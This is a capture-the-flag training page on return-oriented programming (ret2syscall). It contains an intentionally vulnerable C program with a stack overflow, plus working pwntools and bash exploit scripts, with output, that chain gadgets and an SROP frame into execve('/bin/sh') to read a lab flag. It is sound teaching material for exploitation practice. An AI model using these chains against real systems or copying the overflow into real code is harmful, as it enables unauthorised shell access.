# ROP chains (ret2syscall)

> **Category:** PWN · ROP · **Difficulty:** Intermediate · **Owner:** P3 · **Lab demo:** `solves/s06_rop_chain.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [ret2libc (leak libc, return to system)](../ret2libc/README.md) · [Shellcode injection](../shellcode-injection/README.md)
> **Practice first:** exercise P06 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** Return-Oriented Programming: chain small instruction sequences ending in `ret` (gadgets) to set registers and make a syscall like `execve("/bin/sh", 0, 0)`.
- **Objective:** Build a working chain from the binary's own gadgets.
- **Concepts:** Gadgets, calling convention for syscalls (rax, rdi, rsi, rdx), writable memory for strings, SROP.
- **Typical difficulty:** Intermediate.

## Recognition

- Statically linked binary (huge, `file` says *statically linked*) with an overflow.
- NX on, no win, no useful libc functions.
- Challenge says *ROP*, *gadgets*, *syscall*.

## Prerequisites

- `execve`: rax=59, rdi=path, rsi=argv(0), rdx=envp(0), then `syscall`.
- Strings must be in memory: find `/bin/sh` or write it to `.bss` with `read`.
- SROP: `rax=15; syscall` (rt_sigreturn) loads every register from a frame on the stack.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| ROPgadget / ropper | List gadgets | `ROPgadget --binary ./chall \| grep 'pop rdi'` |
| pwntools | Talk to the process/server, pack addresses, find gadgets | `from pwn import *; p64(addr); process('./chall')` |
| pwntools `ROP` | Builds chains automatically | `rop = ROP(elf); rop.execve(addr, 0, 0); rop.chain()` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique) (shows which simple gadgets exist)
- `challenges/pwn/scripts/find_offset.py ./chall` (static) or `--cyclic` (crash + core file)
- `challenges/pwn/scripts/exploit_template.py ./chall > exploit.py` (local / GDB / REMOTE skeleton)

## Solving workflow

1. Offset to the return address.
2. Look for `/bin/sh` (`elf.search`); if absent, plan to `read` it into `.bss`.
3. List gadgets: pop rdi/rsi/rdx/rax, syscall.
4. Let pwntools build `read(0, bss, 8)` + `execve(bss, 0, 0)`; print `rop.dump()` and check it.
5. Send the chain, then the string for the `read`, then `cat flag.txt`.

**If that fails:**
- Missing pop rdx: use `pop rdx; pop rbx; ret`, a `mov` gadget, or SROP.
- `mprotect` + shellcode: make a page executable, then jump to shellcode.

## Worked example (verified in the local lab)

Static binary, NX on, `read(0, buf, 512)` into 48 bytes. Static glibc 2.39 has almost no clean `pop reg; ret` gadgets, so (like older-toolchain CTF binaries) helper gadgets are included.

Challenge files (`public/06/`): `06_rop_chain.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/06_rop_chain.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/06_rop_chain.c`_

```c
#include "common.h"
/* Statically linked, NX on, no win(): build execve("/bin/sh", 0, 0) from gadgets.
   Static glibc 2.39 (CET build) has almost no clean `pop reg; ret` gadgets, so - like the older
   toolchains most CTF binaries are built with - we provide them. Check with ROPgadget first. */
void gadgets(void) { __asm__("pop %rdi; ret; pop %rsi; ret; pop %rdx; ret"); }
void vuln(void) {
    char buf[48];
    puts("ROP me if you can:");
    read(0, buf, 1024);
}

int main(void) { setup(); vuln(); return 0; }
```
<!-- END lab-source src/06_rop_chain.c -->

<!-- BEGIN demo-code s06 -->
_File: `challenges/pwn/scripts/lab/solves/s06_rop_chain.py`_

```python
"""06 ROP chain: static binary, NX, no win(): chain gadgets into execve("/bin/sh", 0, 0)."""
from common import start, chall, step, show, done, find_flag, buffer_offset, protections
from pwn import ROP

elf, path, _ = chall("06")
show("protections", protections(elf))
off = buffer_offset(path)
show("offset", off)
step('No "/bin/sh" string in the binary: first read() it into writable memory (.bss), then execve it')
binsh = elf.bss(0x100)
show("writable address for the string", hex(binsh))
step("Let pwntools find pop rdi / pop rsi / pop rdx / pop rax / syscall gadgets")
rop = ROP(elf)
rop.read(0, binsh, 8)
rop.execve(binsh, 0, 0)
print(rop.dump())
payload = b"A" * off + rop.chain()
_, io = start("06")
io.sendafter(b"can:\n", payload)
io.send(b"/bin/sh\x00")               # consumed by the read() in the chain
io.sendline(b"cat flag.txt; exit")
out = io.recvall(timeout=3)
show("shell output", out)
done(find_flag(out))
```
<!-- END demo-code s06 -->

Output of the verified run:

<!-- BEGIN demo-output s06 -->
```text
$ python3 solves/s06_rop_chain.py
protections: arch=amd64 RELRO=Partial canary=True NX=True PIE=False static
    disassembly: 401978:	lea    rax,[rbp-0x30]  ->  buffer at rbp-0x30
    offset: 56
[*] No "/bin/sh" string in the binary: first read() it into writable memory (.bss), then execve it
    writable address for the string: 0x4abbc0
[*] Let pwntools find pop rdi / pop rsi / pop rdx / pop rax / syscall gadgets
0x0000:         0x401958 pop rdx; ret
0x0008:              0x8 [arg2] rdx = __libc_tsd_LOCALE
0x0010:         0x401956 pop rsi; ret
0x0018:         0x4abbc0 [arg1] rsi = 4897728
0x0020:         0x401954 pop rdi; ret
0x0028:              0x0 [arg0] rdi = 0
0x0030:         0x419630 read
0x0038:         0x42145b pop rax; ret
0x0040:              0xf [arg0] rax = SYS_rt_sigreturn
0x0048:         0x401324 syscall
0x0050:              0x0 uc_flags
0x0058:              0x0 &uc
0x0060:              0x0 uc_stack.ss_sp
0x0068:              0x0 uc_stack.ss_flags
0x0070:              0x0 uc_stack.ss_size
0x0078:              0x0 r8
0x0080:              0x0 r9
0x0088:              0x0 r10
0x0090:              0x0 r11
0x0098:              0x0 r12
0x00a0:              0x0 r13
0x00a8:              0x0 r14
0x00b0:              0x0 r15
0x00b8:         0x4abbc0 rdi
0x00c0:              0x0 rsi
0x00c8:              0x0 rbp
0x00d0:              0x0 rbx
0x00d8:              0x0 rdx
0x00e0:             0x3b rax = SYS_execve
0x00e8:              0x0 rcx
0x00f0:              0x0 rsp
0x00f8:         0x401324 syscall
0x0100:              0x0 eflags
0x0108:             0x33 csgsfs
0x0110:              0x0 err
0x0118:              0x0 trapno
0x0120:              0x0 oldmask
0x0128:              0x0 cr2
0x0130:              0x0 &fpstate
0x0138:              0x0 __reserved
0x0140:              0x0 sigmask
    shell output: b'FLAG{gadgets_all_the_way_down}\n'
[+] FLAG: FLAG{gadgets_all_the_way_down}
```
<!-- END demo-output s06 -->

**Why it works:** pwntools chose `read(0, .bss, 8)` with the pop gadgets and then an SROP frame (`rax=15; syscall`) to set every register for `execve`. It printed the chain with `rop.dump()`, which is how you check what it built.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s06 -->
_File: `challenges/pwn/scripts/lab/solves/s06_rop_chain.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 06 ROP chain from a Kali terminal: ROPgadget --ropchain writes an execve("/bin/sh") chain for static binaries.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/06
file ./chall | cut -d, -f1-2
off=$(( $(objdump -d -M intel ./chall | awk '/<vuln>:/,/^$/' | grep -o 'rbp-0x[0-9a-f]*' | head -1 | cut -d- -f2) + 8 ))
echo "[*] offset $off; generating the chain"
ROPgadget --binary ./chall --ropchain 2>/dev/null | sed -n '/from struct import pack/,$p' > /tmp/chain06.py
echo "    $(grep -c 'p += ' /tmp/chain06.py) gadgets/values in the generated chain"
echo "import sys; sys.stdout.buffer.write(b'A'*$off + p)" >> /tmp/chain06.py
python3 /tmp/chain06.py > /tmp/pay06
( cat /tmp/pay06; sleep 0.5; echo 'cat flag.txt; exit' ) | ./chall | tee /tmp/o06 | tail -2
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o06 | head -1)"
```
<!-- END demo-kali s06 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s06 -->
```text
$ bash solves/s06_rop_chain.sh
./chall: ELF 64-bit LSB executable, x86-64
[*] offset 56; generating the chain
    76 gadgets/values in the generated chain
ROP me if you can:
FLAG{gadgets_all_the_way_down}
[+] FLAG: FLAG{gadgets_all_the_way_down}
```
<!-- END demo-kali-output s06 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Trusting `checksec` canary=True on static binaries (glibc's own functions use canaries; vuln may not).
- Forgetting to send the `/bin/sh` bytes the chain's `read` is waiting for.
- Bad bytes (newline) inside gadget addresses for `gets`-style input.

### Advanced techniques and variations

- Stack pivot (`leave; ret`, `xchg rsp`) when the overflow is short.
- SROP-only chains; ret2csu; JOP/COP.

## Quick reference

| Clue / situation | First action |
|---|---|
| Static + overflow | ROP execve / SROP |
| No /bin/sh string | `read` it into .bss first |
